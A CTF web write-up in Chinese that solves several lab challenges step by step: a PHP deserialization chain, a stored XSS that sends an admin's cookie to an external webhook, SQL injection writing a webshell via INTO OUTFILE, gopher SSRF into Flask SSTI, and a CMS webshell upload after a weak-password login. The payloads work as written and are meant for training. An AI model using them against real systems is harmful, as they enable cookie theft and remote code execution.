# WEEK4 WEB WRITE UP
## 小羊走迷宫
访问http://靶机地址/

可见如下PHP代码

    <?php
    include "flag.php";
    error_reporting(0);
    class startPoint{
        public $direction;
        function __wakeup(){
            echo "gogogo出发咯 ";
            $way = $this->direction;
            return $way();
        }
    }
    class Treasure{
        protected $door;
        protected $chest;
        function __get($arg){
            echo "拿到钥匙咯，开门！ ";
            $this -> door -> open();
        }
        function __toString(){
            echo "小羊真可爱! ";
            return $this -> chest -> key;
        }
    }
    class SaySomething{
        public $sth;
        function __invoke()
        {
            echo "说点什么呢 ";
            return "说： ".$this->sth;
        }
    }
    class endPoint{
        private $path;
        function __call($arg1,$arg2){
            echo "到达终点！现在尝试获取flag吧"."<br>";
            echo file_get_contents($this->path);
        }
    }

    if ($_GET["ma_ze.path"]){
        unserialize(base64_decode($_GET["ma_ze.path"]));
    }else{
        echo "这个变量名有点奇怪，要怎么传参呢？";
    }
    ?>
结合题目提示可知，需要使用反序列化和伪协议，并且设计ma_ze.path参数，来获取flag.php中的内容

图片中所示的迷宫，暗示反序列化POP链的构造顺序
<img src="迷宫.png" style="height:500px">
此时题目提示了：

>这个变量名有点奇怪，要怎么传参呢？

首先尝试传参?ma_ze.path=1，上传后无效；

在参数传递时，. 是非法变量名，会被 PHP 处理成 _，这导致无法直接传递想要的参数 ma_ze.path
>然而，php 这样的处理只会处理一次，在首次处理后不会继续处理随后的违规字符(引自newstarctf2024官方wp)

~~那么尝试传参?ma.ze.path=1，上传后无效；百思不得其解，于是决定效仿去年的wp~~

尝试传参?ma[ze.path=1，上传后“这个变量名有点奇怪，要怎么传参呢？”消失，说明绕过成功

下一步是构建POP链，按照提示可以写出如下链：

    O(Object(对象)):10(类名长度):"startPoint"(类名):1(对象属性的数量):{(开始属性定义)
        s（字符串属性）:9（属性名长度）:"direction"（属性名）;(后跟属性)(下同)
        O:12:"SaySomething":1:{
            s:3:"sth";
            O:8:"Treasure":1:{
                s:8:"\0(空字符)*\0chest"(protect属性名);
                O:8:"Treasure":1:{
                    s:7:"\0*\0door";
                    O:8:"endPoint":1:{
                        s:14:"\0endPoint\0path"(private属性名);s:8:"flag.php";
                    }
                }
            }
        }
    }
利用python可以获得该POP链的base64编码

    import base64

    payload = (
        'O:10:"startPoint":1:{'
            's:9:"direction";'
            'O:12:"SaySomething":1:{'
                's:3:"sth";'
                'O:8:"Treasure":1:{'
                    's:8:"\0*\0chest";'
                    'O:8:"Treasure":1:{'
                        's:7:"\0*\0door";'
                        'O:8:"endPoint":1:{'
                            's:14:"\0endPoint\0path";s:8:"flag.php";'
                        '}'
                    '}'
                '}'
            '}'
        '}'
    )

    b64_payload = base64.b64encode(payload.encode()).decode()
    print(b64_payload)
可见返回：
>gogogo出发咯 说点什么呢 小羊真可爱! 拿到钥匙咯，开门！ 到达终点！现在尝试获取flag吧

说明组成链式成功的，但是因为直接访问php文件获取的是执行后的结果，所以没有显示flag选择利用伪协议来获取flag的base64编码，将
>'s:14:"\0endPoint\0path";s:8:"flag.php";'

改为
>'s:14:"\0endPoint\0path";s:52:"php://filter/convert.base64-encode/resource=flag.php";'

可见返回
>gogogo出发咯 说点什么呢 小羊真可爱! 拿到钥匙咯，开门！ 到达终点！现在尝试获取flag吧 flag.php的base64编码

解码后可获得
><?php $flag="flag{flag值}"; ?>

尝试提交，成功

---
## 小E的留言板
访问http://靶机地址/

这是一个用户登录界面，随便注册一个用户名登录，进入到留言界面

发现有一个留言栏，有个小E用户可能会查的留言，自己也可以访问自己的留言界面，此时因为需要登录，有普通用户和小E用户的区别，合理怀疑需要获取小E用户的cookie来登录小E的界面来查看什么

因为小E用户会查看我的留言，合理猜测是XSS漏洞

先测试一下留言框里能否运行script的代码，输入`<script>alert(1)</script>`，发现留言变成了`alert(1)/`可见有过滤机制

接下来尝试输入xss常用的一些payload查看过滤情况，例如`<`、`>`、`script`、`onfocus`、`on`、`"`……
可以发现，`<`、`>`、`script`、`focus`、`on`都被过滤了，接下来访问我的留言板使用开发者工具查看响应显示
`<input type="text" class="form-control" value="alert(1)/" readonly="" style="background: transparent;border: none;padding: 0;font-size: 16px;width: 100%;">`

合理猜测这是把输入直接放在value中，例如**value="$payload"**，输入`"a="`进行测试，响应显示
`<input type="text" class="form-control" value="" a="" readonly="" style="background: transparent;border: none;padding: 0;font-size: 16px;width: 100%;">`

说明这个方式是正确的，接下来尝试绕过过滤：
1. 尝试大小写绕过 失败
2. 猜测可能只过滤一遍黑名单内容，那么尝试输入`oonn`，并观察结果变化；可见留言板显示`on`

绕过成功，接下来构建测试payload：首先关闭**value**属性`"`；然后测试常见xss攻击使用的**onfocus**`oonnfofocuscus=alert(1)`；然后为防止出错，给一个空的属性`a="`，即输入
>"oonnfofocuscus=alert(1) a="

发送后单击输入框，看见alert提示，测试成功

接下来打开webhook网站，复制这一串网址
<img src="webhook.png" style="height:500px">
然后将 `alert(1)` 改为`fetch('复制的网址?cookie=' + document.cookie)`，并且因为不能保证小E会点击输入框，再添加上**autofocus**`autofofocuscus`，即输入
>"oonnfofocuscus=fetch('复制的网址?cookie='+document.cookie) autofofocuscus a="

然后再次访问webhook集合看到小E的请求
<img src="webhook2.png" style="height:500px">
发现cookie就是flag，尝试提交，成功

---
## sqlupload
访问http://靶机地址/

看到一个文件上传界面，上传一个shell.php

    <?php @eval($_POST["cmd"]);?>
上传成功，点击文档列表中的shell.php可以看见输入的内容`<?php @eval($_POST["cmd"]);?>`，
说明打开并运行shell.php并非此题的解法

发现题名为sqlupload，认为本题应该与sql注入有关，下载附件并查看

在文件dockerfile中
```
COPY ./src/ /var/www/html/
COPY ./readFlag.c /root/readFlag.c
RUN gcc /root/readFlag.c -o /readFlag
RUN chown root:root /readFlag && chmod 4755 /readFlag
```
提示我们
1. 目前网站的根目录在/var/www/html/
2. 需要调用/readFlag程序

阅读文件readFlag.c中可以知道这个文件就是用来读取flag的

在文件start.sh中
```
echo "secure_file_priv=\"\"" >> /etc/mysql/mysql.conf.d/mysqld.cnf
echo "user=root" >> /etc/mysql/mysql.conf.d/mysqld.cnf
```
可知数据库具有ROOT权限，而且可以读写任意文件，即可以使用`INTO OUTFILE`来对文件进行写入操作

在文件getFileContent.php中可见
```
$id = isset($_GET['id']) ? (int) $_GET['id'] : 0;
$res = $mysqli->query("SELECT filename, content FROM uploads WHERE id = $id LIMIT 1");
```
id经过强制类型转换，不易成为注入点

在文件getFileList.php中可见
```
$order = $_GET['order'] ?? "upload_time";
if (!preg_match("/upload_time|id/", $order)) {
    json_error("非法的 order 参数", 400);
}
$sql = "SELECT id, filename, upload_time FROM uploads ORDER BY $order";
```
此处的正则匹配，order参数只要包含upload_time或id就能绕过

认为此处是注入点

那么访问/getFileList.php?order=id，返回：
>[{"id":1,"filename":"shell.php","upload_time":"上传时间"}]

接下来利用INTO OUTFILE就能读取flag了，payload如下
id INTO OUTFILE '/var/www/html/flag.php (根目录下的php文件，为了让php代码按照php格式执行)' LINES TERMINATED BY '<?php system("/readFlag"); ?>'

报错
>{"success":false,"message":"查询异常: Call to a member function fetch_assoc() on bool"}

查看源代码
```
$result = $mysqli->query($sql);

    $rows = [];
    if ($result) {
        while ($row = $result->fetch_assoc()) {
            $rows[] = [
                'id' => (int)$row['id'],
                'filename' => $row['filename'],
                'upload_time' => $row['upload_time'],
            ];
        }
        $result->free();
    }
```
可知是`$row = $result->fetch_assoc()`出错，说明此前`$result = $mysqli->query($sql);`已经执行成功

那么直接访问https://靶机地址/flag.php
返回
>1 shell.php 上传时间 flag{flag内容}

尝试提交，成功

---
## ssti在哪里？
访问https://靶机地址/ 可见一个网址输入界面，想到是SSRF漏洞让用户可以从外部服务访问到内部服务

下载附件，可在docker-compose.yaml中发现
```
ports:
    - "20001:80"        # 暴露 PHP 服务端口
```
外部端口 20001 映射到内部端口 80，暴露 PHP 服务端口

在dockerfile中可知
```
ENV ICQ_FLAG=flag{test_flag}
```
flag在环境变量中

在index.php中
```
if ($_SERVER["REQUEST_METHOD"] == "POST" && isset($_POST['url'])) {
    $url = $_POST['url'];
```
说明只接受POST方法传的url参数

在app.py中
```
def handle_request():
    
    name = request.form.get('name','')
    data = {"template":name}
    res = requests.post('http://localhost:5001/',data=data).text
    return res

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000)
```
说明会将name参数转发到internal_web服务中，但是php代码只接受url参数，需要想办法绕过；并且app.py的端口是5000

在internal_web.py中
```
@app.route('/', methods=['GET','POST'])
def index():
    template = request.form.get('template', 'Hello World!')
    return render_template_string(template)

if __name__ == '__main__':
    app.run(host='127.0.0.1', port=5001)
```
代码`return render_template_string(template)`存在SSTI风险；并且internal_web的端口是5001

那么在/index.php界面输入`127.0.0.1:5001?template={{7*7}}`，期待输出49，但输出`Hello World!`，查看问题所在，发现`template = request.form.get('template', 'Hello World!')`，template需要从form中获取而不是args

可知，gopher协议可以直接构造完整的TCP数据流，接下来使用gopher协议来发送表单，此处payload为
`gopher://127.0.0.1:5001/_POST / HTTP/1.1%0D%0AHost: 127.0.0.1:5001%0D%0AContent-Type: application/x-www-form-urlencoded%0D%0AContent-Length: 16%0D%0A%0D%0Atemplate={{7*7}}`
其中Host,Content-Type,Content-Length为POST请求中必须有的请求头，%0D%0A为换行符；Content-Type指定了请求体的格式为表单数据

发送请求，返回

    HTTP/1.0 200 OK
    Content-Type: text/html; charset=utf-8
    Content-Length: 2
    Server: Werkzeug/2.0.3 Python/3.9.2
    Date: Mon, 27 Oct 2025 16:57:30 GMT

    49
说明SSTI成功，那么更改请求体为template={{lipsum.__globals__.os.environ.get('ICQ_FLAG')}}并相应地更改Content-Length，发送请求，返回

    HTTP/1.0 200 OK
    Content-Type: text/html; charset=utf-8
    Content-Length: 42
    Server: Werkzeug/2.0.3 Python/3.9.2
    Date: Mon, 27 Oct 2025 17:16:16 GMT

    flag{flag内容}
尝试提交，成功

---
## 武功秘籍
提示了CVE

访问https://靶机地址/ 可见稻草人企业站

搜索可知这是cnvd_2020_27175漏洞

点击首页旁的新闻中心发现进入了后台登录界面

打开开发者工具，在元素选项卡可见提示：
>密码不是很强

可知是弱密码登录，多次尝试可知admin|admin即可登录

进入到后台首页，点击添加新闻，提示当前没有新闻类

回到首页，点击添加新闻类，类名设置为shell

回到首页，点击添加新闻，然后上传一个内容为`<?php @eval($_POST["cmd"]); ?>`的shell.php，其余内容随便填，然后打开BP抓包，点击页面下端的添加新闻，可以看到BP出现如下内容
```
Content-Disposition: form-data; name="logo"; filename="shell.php"
Content-Type: application/octet-stream

<?php @eval($_POST["cmd"]); ?>
```
猜测可能会检测MIME，将`Content-Type: application/octet-stream`改为`Content-Type: image/jpeg`后放行请求

停止抓包，然后在**系统管理**的**文件管理器**中的**uploads**文件夹中的**news**文件夹中的**日期**文件夹中可以找到这个php

单击打开php文件，复制地址，然后使用蚁剑托管
<img src="antsword.png" style="height:500px">
在flag文件中可以看到flag{flag内容}

尝试提交，成功
